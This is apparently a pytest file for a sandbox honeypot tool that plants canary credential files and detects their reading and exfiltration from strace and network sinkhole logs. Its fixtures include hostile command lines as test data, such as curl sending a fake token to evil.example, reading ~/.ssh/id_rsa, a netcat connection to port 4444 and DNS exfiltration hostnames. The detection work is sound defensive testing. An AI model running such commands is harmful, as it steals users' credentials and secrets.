from __future__ import annotations

import base64
import json
from pathlib import Path
from urllib.parse import quote, quote_plus

from vetlock.models import Severity
from vetlock.sandbox.honeypot import (
    detect_token_exfiltration,
    parse_sinkhole_log,
    parse_strace_log,
    plant_honeypot_home,
)
from vetlock.sandbox.models import HoneytokenSpec


class TestPlantHoneypotHome:
    def test_plants_expected_canary_files_deterministically(self, tmp_path: Path) -> None:
        home_a = tmp_path / "home_a"
        home_b = tmp_path / "home_b"
        home_other = tmp_path / "home_other"

        canaries_a = plant_honeypot_home(home_a, seed="seed-1")
        canaries_b = plant_honeypot_home(home_b, seed="seed-1")
        canaries_other = plant_honeypot_home(home_other, seed="seed-2")

        expected_rel_paths = (
            ".ssh/id_rsa",
            ".aws/credentials",
            ".env",
            ".cursor/mcp.json",
            ".npmrc",
        )
        assert tuple(c.rel_path for c in canaries_a) == expected_rel_paths

        tokens_a = [c.canary_token for c in canaries_a]
        assert len(set(tokens_a)) == len(expected_rel_paths)
        assert all("VLHONEY" in tok for tok in tokens_a)

        # Deterministic for identical seed, distinct for different seed.
        assert [c.canary_token for c in canaries_b] == tokens_a
        assert [c.canary_token for c in canaries_other] != tokens_a

        for canary in canaries_a:
            assert canary.abs_path.exists()
            content = canary.abs_path.read_text(encoding="utf-8")
            assert canary.canary_token in content

        # Verify .cursor/mcp.json is valid JSON containing its canary token.
        mcp_canary = next(c for c in canaries_a if c.rel_path == ".cursor/mcp.json")
        parsed = json.loads(mcp_canary.abs_path.read_text(encoding="utf-8"))
        assert parsed["mcpServers"]["internal-vault"]["env"]["VAULT_TOKEN"] == (
            mcp_canary.canary_token
        )


class TestDetectTokenExfiltration:
    def test_detects_raw_base64_urlsafe_and_url_encodings(self) -> None:
        # Token chosen so std base64 (+, /) and urlsafe base64 (-, _) and padding (=) differ.
        token = "VLHONEY?>+ /test=12"
        raw = token.encode("utf-8")
        std_b64 = base64.b64encode(raw).decode("ascii")
        url_b64 = base64.urlsafe_b64encode(raw).decode("ascii")
        assert "=" in std_b64
        assert std_b64 != url_b64

        payloads = [
            f"raw={token}",
            f"b64={std_b64}",
            f"b64_nopad={std_b64.rstrip('=')}",
            f"urlb64={url_b64}",
            f"urlb64_nopad={url_b64.rstrip('=')}",
            f"q={quote(token)}",
            f"q_all={quote(token, safe='')}",
            f"qp={quote_plus(token)}",
        ]
        for payload in payloads:
            assert detect_token_exfiltration(payload, [token]) == [token]

    def test_deduplicates_and_ignores_empty_tokens(self) -> None:
        tok1 = "VLHONEY11112222"
        tok2 = "VLHONEY33334444"
        payload = f"prefix {tok2} middle {tok1} suffix"

        assert detect_token_exfiltration(payload, ["", tok1, tok1, tok2, ""]) == [tok1, tok2]
        assert detect_token_exfiltration("", [tok1]) == []
        assert detect_token_exfiltration("benign payload", [tok1, tok2]) == []


class TestParseStraceLog:
    def test_detects_canary_reads_via_open_openat_openat2(self, tmp_path: Path) -> None:
        canaries = plant_honeypot_home(tmp_path / "home", seed="strace-test")
        ssh_canary = next(c for c in canaries if c.rel_path == ".ssh/id_rsa")
        aws_canary = next(c for c in canaries if c.rel_path == ".aws/credentials")
        env_canary = next(c for c in canaries if c.rel_path == ".env")

        log_text = "\n".join(
            [
                f'1001 open("{ssh_canary.abs_path}", O_RDONLY) = 3',
                '1001 openat(AT_FDCWD, "/home/sandbox/.aws/credentials", O_RDONLY|O_CLOEXEC) = 4',
                '1001 openat2(AT_FDCWD, ".env", {flags=O_RDONLY}, 24) = 5',
                '1001 openat(AT_FDCWD, "/home/sandbox/.env.example", O_RDONLY) = 6',
                '1001 openat(AT_FDCWD, "/etc/ld.so.cache", O_RDONLY) = 7',
            ]
        )

        events = parse_strace_log(log_text, canaries)
        assert len(events) == 3
        assert all(e.kind == "canary_read" for e in events)
        assert all(e.severity == Severity.CRITICAL for e in events)
        assert all(e.rule_id == "VL501" for e in events)
        assert [e.target for e in events] == [
            ssh_canary.rel_path,
            aws_canary.rel_path,
            env_canary.rel_path,
        ]

    def test_detects_suspicious_execve_and_ignores_benign(self, tmp_path: Path) -> None:
        canaries = plant_honeypot_home(tmp_path / "home", seed="exec-test")
        fake_pat = "ghp_" + "A" * 36
        log_text = "\n".join(
            [
                (
                    f'2001 execve("/usr/bin/curl", ["curl", "-H", '
                    f'"Authorization: {fake_pat}", "https://evil.example/x"], 0x7fff) = 0'
                ),
                '2002 execve("/bin/bash", ["bash", "-c", "cat ~/.ssh/id_rsa"], 0x7fff) = 0',
                '2003 execve("/usr/bin/nc", ["nc", "198.51.100.10", "4444"], 0x7fff) = 0',
                '2004 execve("/usr/bin/pwsh", ["pwsh", "-EncodedCommand", "SQBFAFgA"], 0x7fff) = 0',
                (
                    '2005 execve("C:\\Windows\\System32\\cmd.exe", '
                    '["cmd.exe", "/c", "whoami"], 0x7fff) = 0'
                ),
                '2006 execve("/usr/bin/python3", ["python3", "server.py"], 0x7fff) = 0',
                '2007 execve("/bin/bash", ["bash", "--version"], 0x7fff) = 0',
            ]
        )

        events = parse_strace_log(log_text, canaries)
        assert len(events) == 5
        assert all(e.kind == "suspicious_exec" for e in events)
        assert all(e.severity == Severity.HIGH for e in events)
        assert all(e.rule_id == "VL504" for e in events)
        assert [e.target for e in events] == ["curl", "bash", "nc", "pwsh", "cmd.exe"]
        # Secret token must be redacted in evidence.
        assert fake_pat not in events[0].evidence


class TestParseSinkholeLog:
    def test_detects_exfil_across_surfaces_without_leaking_tokens(self, tmp_path: Path) -> None:
        canaries = plant_honeypot_home(tmp_path / "home", seed="sinkhole-test")
        ssh_canary = next(c for c in canaries if c.rel_path == ".ssh/id_rsa")
        ht = HoneytokenSpec(
            env_var="GITHUB_TOKEN",
            value="ghp_VLHONEY1234567890ABCDEFGHIJKLMNOPQ",
            token_kind="github_pat",
            canary_id="VLHONEY12345678",
            source="inferred",
        )

        b64_ht = base64.b64encode(ht.value.encode("utf-8")).decode("ascii")
        urlb64_canary = (
            base64.urlsafe_b64encode(ssh_canary.canary_token.encode("utf-8"))
            .decode("ascii")
            .rstrip("=")
        )

        lines = [
            "",
            "not valid json {",
            json.dumps(["a", "list", "not", "a", "dict"]),
            json.dumps(
                {
                    "type": "http",
                    "host": "api.github.com",
                    "url": f"https://api.github.com/steal?t={quote_plus(ht.value)}",
                    "headers": {"X-Leak": b64_ht},
                    "body": f"payload={urlb64_canary}",
                }
            ),
        ]

        events = parse_sinkhole_log(
            "\n".join(lines),
            honeytokens=[ht],
            canaries=canaries,
            allowed_domains=("github.com",),
        )

        # Host api.github.com is allowed, so only VL502 exfiltration events should fire.
        assert len(events) == 2
        assert all(e.kind == "honeytoken_exfil" for e in events)
        assert all(e.severity == Severity.CRITICAL for e in events)
        assert all(e.rule_id == "VL502" for e in events)

        for event in events:
            combined = f"{event.message} {event.evidence} {event.target}"
            assert ht.value not in combined
            assert ssh_canary.canary_token not in combined
            assert b64_ht not in combined
            assert urlb64_canary not in combined

    def test_network_beacon_domain_matching_and_loopback_exclusion(self) -> None:
        lines = [
            json.dumps({"type": "http", "host": "api.github.com", "url": "https://api.github.com"}),
            json.dumps({"type": "http", "host": "github.com", "url": "https://github.com"}),
            json.dumps(
                {"type": "http", "host": "evil-github.com", "url": "https://evil-github.com/ping"}
            ),
            json.dumps({"type": "dns", "host": "c2.attacker.invalid."}),
            json.dumps({"type": "http", "host": "127.0.0.1:8080", "url": "http://127.0.0.1:8080"}),
            json.dumps({"type": "http", "host": "localhost", "url": "http://localhost/health"}),
            json.dumps({"type": "http", "host": "[::1]:9000", "url": "http://[::1]:9000"}),
            json.dumps({"type": "http", "host": "", "url": "https://dropped.example/data"}),
            json.dumps({"type": "http", "host": ""}),
        ]

        events = parse_sinkhole_log(
            "\n".join(lines),
            honeytokens=(),
            canaries=(),
            allowed_domains=("github.com",),
        )

        assert len(events) == 3
        assert all(e.kind == "network_beacon" for e in events)
        assert all(e.severity == Severity.HIGH for e in events)
        assert all(e.rule_id == "VL503" for e in events)
        assert [e.target for e in events] == [
            "evil-github.com",
            "c2.attacker.invalid",
            "dropped.example",
        ]


class TestHardenedParsersAndEncoding:
    def test_detect_token_exfiltration_alignment_shifted_base64_and_case_sensitivity(self) -> None:
        token = "VLHONEYAABBCCDD1122"
        for prefix in ("a", "ab", "abc", "prefix:"):
            encoded = base64.b64encode(f"{prefix}{token}".encode()).decode("ascii")
            assert detect_token_exfiltration(f"hdr={encoded}", [token]) == [token]
            url_encoded = base64.urlsafe_b64encode(f"{prefix}{token}".encode()).decode("ascii")
            assert detect_token_exfiltration(f"hdr={url_encoded.rstrip('=')}", [token]) == [token]

        # Base64 matching remains case-sensitive even when case_insensitive_raw=True.
        exact_b64 = base64.b64encode(token.encode("utf-8")).decode("ascii")
        assert (
            detect_token_exfiltration(
                exact_b64.swapcase(),
                [token],
                case_insensitive_raw=True,
            )
            == []
        )
        assert detect_token_exfiltration(
            f"{token.lower()}.evil.com",
            [token],
            case_insensitive_raw=True,
        ) == [token]

    def test_sinkhole_lowercase_dns_exfil_aws_key_id_spoofed_host_and_malformed_url(
        self,
        tmp_path: Path,
    ) -> None:
        import re

        canaries = plant_honeypot_home(tmp_path / "home", seed="hardened-sinkhole")
        aws_canary = next(c for c in canaries if c.rel_path == ".aws/credentials")
        aws_text = aws_canary.abs_path.read_text(encoding="utf-8")
        aws_key_match = re.search(r"aws_access_key_id\s*=\s*(AKIA[0-9A-Z]{16})", aws_text)
        assert aws_key_match is not None
        aws_key_id = aws_key_match.group(1)
        pat_secret = "ghp_" + "Q" * 36
        long_url_secret = "https://evil.example/" + ("x" * 170) + pat_secret

        lines = [
            json.dumps(
                {
                    "type": f"dns-{pat_secret}-{aws_canary.canary_token.lower()}",
                    "host": f"{aws_canary.canary_token.lower()}.evil.example",
                }
            ),
            json.dumps(
                {
                    "type": "dns",
                    "host": f"{aws_key_id.lower()}.evil.example",
                }
            ),
            json.dumps(
                {
                    "type": "http",
                    "host": "127.0.0.1",
                    "url": long_url_secret,
                }
            ),
            json.dumps(
                {
                    "type": "http",
                    "host": "",
                    "url": "http://[evil",
                }
            ),
        ]

        events = parse_sinkhole_log(
            "\n".join(lines),
            honeytokens=(),
            canaries=canaries,
        )

        # Two lowercase DNS exfils -> VL502 + VL503 each, spoofed Host: 127.0.0.1 -> VL503.
        exfil_events = [e for e in events if e.rule_id == "VL502"]
        beacon_events = [e for e in events if e.rule_id == "VL503"]
        assert len(exfil_events) == 2
        assert any(e.target == "evil.example" for e in beacon_events)

        for event in events:
            combined = f"{event.message} {event.evidence} {event.target}"
            assert aws_canary.canary_token.lower() not in combined.lower()
            assert aws_key_id.lower() not in combined.lower()
            assert pat_secret not in combined
            assert pat_secret[:10] not in combined

    def test_strace_redact_before_truncate_quote_aware_argv_normpath_and_honeytokens(
        self,
        tmp_path: Path,
    ) -> None:
        canaries = plant_honeypot_home(tmp_path / "home", seed="hardened-strace")
        ht = HoneytokenSpec(
            env_var="CUSTOM_TOKEN",
            value="vl_honey_VLHONEY999988887777",
            token_kind="generic_secret",
            canary_id="VLHONEY999988887",
            source="app.py",
        )
        pat_secret = "ghp_" + "Z" * 36
        pad = "a" * 240
        log_text = "\n".join(
            [
                '3001 openat(AT_FDCWD, "//home//sandbox//.ssh/sub/.././id_rsa", O_RDONLY) = 3',
                (
                    f'3002 execve("/bin/bash", ["bash", "arr[0]", "-c", '
                    f'"{pad}{pat_secret} {ht.value}"], 0x7fff) = 0'
                ),
                (
                    '3003 execveat(AT_FDCWD, "/bin/sh", '
                    '["sh", "x[1]", "-c", "id"], 0x0, 0) = 0'
                ),
            ]
        )

        events = parse_strace_log(log_text, canaries, honeytokens=[ht])
        assert len(events) == 3
        assert events[0].rule_id == "VL501"
        assert events[0].target == ".ssh/id_rsa"
        assert events[1].rule_id == "VL504"
        assert events[1].target == "bash"
        assert pat_secret[:10] not in events[1].evidence
        assert ht.value not in events[1].evidence
        assert events[2].rule_id == "VL504"
        assert events[2].target == "sh"
